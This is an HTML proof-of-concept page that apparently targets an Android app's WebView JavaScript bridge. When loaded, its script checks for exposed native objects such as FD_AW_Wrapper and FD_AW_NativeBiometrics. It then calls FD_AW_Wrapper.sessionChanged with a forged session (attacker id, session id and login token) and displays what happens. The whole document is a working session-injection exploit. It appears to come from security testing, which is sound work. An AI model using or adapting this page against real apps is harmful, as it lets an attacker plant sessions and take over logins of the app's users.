<!doctype html><html><head><meta name="viewport" content="width=device-width,initial-scale=1">
<title>FD-POC-LOGIN</title></head><body style="font:13px monospace;padding:10px">
<h3>FD AW bridge PoC</h3><pre id="o">running...</pre>
<script>
const L=[];
function p(k,v){L.push(k+" = "+v);document.getElementById('o').textContent=L.join("\n");}
p("href",location.href);
p("AndroidWrapper",typeof AndroidWrapper);
p("FD_AW_Wrapper",typeof FD_AW_Wrapper);
p("FD_AW_NativeBiometrics",typeof FD_AW_NativeBiometrics);
try{p("aw.sessionChanged","calling");FD_AW_Wrapper.sessionChanged(JSON.stringify({id:"attacker",session_id:"attacker-session",login_token:"attacker-token",date_created:"2026-11-30T00:00:00Z"}));p("aw.sessionChanged","returned")}catch(e){p("aw.sessionChanged","ERR "+e)}
</script></body></html>
